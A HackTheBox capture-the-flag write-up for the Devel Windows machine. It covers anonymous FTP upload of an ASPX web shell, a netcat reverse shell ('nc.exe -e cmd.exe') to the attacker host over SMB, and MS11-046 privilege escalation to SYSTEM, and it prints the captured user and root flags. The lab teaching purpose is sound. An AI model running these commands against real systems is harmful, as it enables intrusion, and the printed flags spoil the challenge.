---
title: "Devel HackTheBox Writeup: Anonymous FTP, ASPX Shell and MS11-046"
description: >-
  Devel HackTheBox Easy Windows machine writeup covering anonymous FTP, an ASPX
  web shell, reverse shell access, and MS11-046 privilege escalation.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - windows
  - easy
  - devel
  - aspnet-client
  - iisstart-htm
  - welcome-png
  - penetration-testing
  - privilege-escalation
---

# Devel

{% embed url="https://app.hackthebox.com/machines/Devel" %}

{% hint style="warning" %}
**Skills:**

* Anonymous FTP access
* ASPX web shell upload
* MS11-046 kernel privilege escalation
{% endhint %}

## Reconnaissance

### Workspace setup

```bash
mkdir Devel
cd !$
```

<figure><img src="../../../.gitbook/assets/image (839).png" alt=""><figcaption></figcaption></figure>

### Host discovery

A TTL of 128 indicates that the target is likely running Windows.

```bash
ping -c 1 10.129.5.142
```

<figure><img src="../../../.gitbook/assets/image (861).png" alt=""><figcaption></figcaption></figure>

### Port scanning

Run a full TCP scan to identify open ports:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.5.142 -oG allPorts
```

Ports 21 and 80 are open.

<figure><img src="../../../.gitbook/assets/image (863).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (881).png" alt=""><figcaption></figcaption></figure>

Run a targeted scan to identify the exposed services:

```bash
nmap -sCV -p80,21 10.129.5.142 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (901).png" alt=""><figcaption></figcaption></figure>

## Initial access

### Anonymous FTP access

FTP accepts anonymous authentication and maps to the web server on port 80.

List the FTP directory after authenticating:

```bash
ftp anonymous@10.129.5.142
ls
```

The directory contains `aspnet_client`, `iisstart.htm`, and `welcome.png`. These are standard IIS web-root files.

The web server displays the default `welcome.png` image.

<figure><img src="../../../.gitbook/assets/image (923).png" alt=""><figcaption></figcaption></figure>

Create a test file locally and upload it to verify write permissions:

```bash
echo test > test.txt
put test.txt
```

The upload succeeds. Accessing `http://10.129.5.142/test.txt` confirms that FTP uploads are served by IIS.

<figure><img src="../../../.gitbook/assets/image (788).png" alt=""><figcaption></figcaption></figure>

### ASPX web shell

{% embed url="https://raw.githubusercontent.com/cldrn/davtest/refs/heads/master/backdoors/aspx_cmd.aspx" %}

Download the ASPX web shell:

```bash
wget https://raw.githubusercontent.com/cldrn/davtest/refs/heads/master/backdoors/aspx_cmd.aspx
```

Upload it through FTP:

```bash
put aspx_cmd.aspx
```

<figure><img src="../../../.gitbook/assets/image (793).png" alt=""><figcaption></figcaption></figure>

Open `http://10.129.5.142/aspx_cmd.aspx` to execute commands.

The web shell provides remote command execution:

```bash
whoami

iis apppool\web
```

<figure><img src="../../../.gitbook/assets/image (794).png" alt=""><figcaption></figcaption></figure>

### Reverse shell

Copy `nc.exe` to the current directory. This binary creates the interactive Windows shell:

```bash
cp /usr/share/seclists/Web-Shells/FuzzDB/nc.exe .
```

Start an SMB server to share the executable:

```bash
sudo ~/.local/bin/smbserver.py smbFolder $(pwd) -smb2support
```

<figure><img src="../../../.gitbook/assets/image (805).png" alt=""><figcaption></figcaption></figure>

Start a listener on port 4444:

```bash
sudo rlwrap nc -nvlp 4444
```

Execute these commands through the web shell. The first command copies Netcat from the SMB share. The second connects back to the listener:

```bash
copy \\10.10.15.2\smbFolder\nc.exe C:\Users\Public\nc.exe
C:\Users\Public\nc.exe -e cmd.exe 10.10.15.2 4444
```

<figure><img src="../../../.gitbook/assets/image (806).png" alt=""><figcaption></figcaption></figure>

The shell runs as `iis apppool\web`. This account has limited privileges.

## Privilege escalation

### System information

```bash
systeminfo
```

This reveals the Windows version and system details.

<figure><img src="../../../.gitbook/assets/image (825).png" alt=""><figcaption></figcaption></figure>

The target runs Windows 7 Enterprise.

### MS11-046

`systeminfo` identifies Windows 7 Enterprise, build `7600`. This unpatched version is a candidate for known local kernel exploits.

MS11-046 is a local privilege-escalation vulnerability. It needs existing code execution on the host. It does not exploit SMB remotely.

Use the MS11-046 kernel exploit:

{% embed url="https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS11-046" %}

Clone the exploit repository:

```bash
git clone https://github.com/SecWiki/windows-kernel-exploits
```

Move to the exploit directory:

```bash
cd windows-kernel-exploits/MS11-046
```

Share the executable with the target over SMB:

```bash
sudo ~/.local/bin/smbserver.py smbFolder $(pwd) -smb2support
```

<figure><img src="../../../.gitbook/assets/image (968).png" alt=""><figcaption></figcaption></figure>

Copy the executable from the Windows shell into a writable directory:

```bash
copy \\10.10.15.2\smbFolder\ms11-046.exe c:\Users\Public\Downloads\ms11-046.exe
```

<figure><img src="../../../.gitbook/assets/image (976).png" alt=""><figcaption></figcaption></figure>

Confirm the current user, then run the exploit:

```bash
whoami

iis apppool\web
```

```bash
.\ms11-046.exe
```

The exploit returns an `NT AUTHORITY\SYSTEM` shell:

```bash
whoami

nt authority\system
```

<figure><img src="../../../.gitbook/assets/image (1013).png" alt=""><figcaption></figcaption></figure>

## Flags

```bash
type c:\Users\babis\Desktop\user.txt

0efea4c5e140c594ce1ca88594b3d7dc

type c:\Users\Administrator\Desktop\root.txt

3d360ef3c74b5936a51971a8f7383c11
```

<figure><img src="../../../.gitbook/assets/image (1014).png" alt=""><figcaption></figcaption></figure>
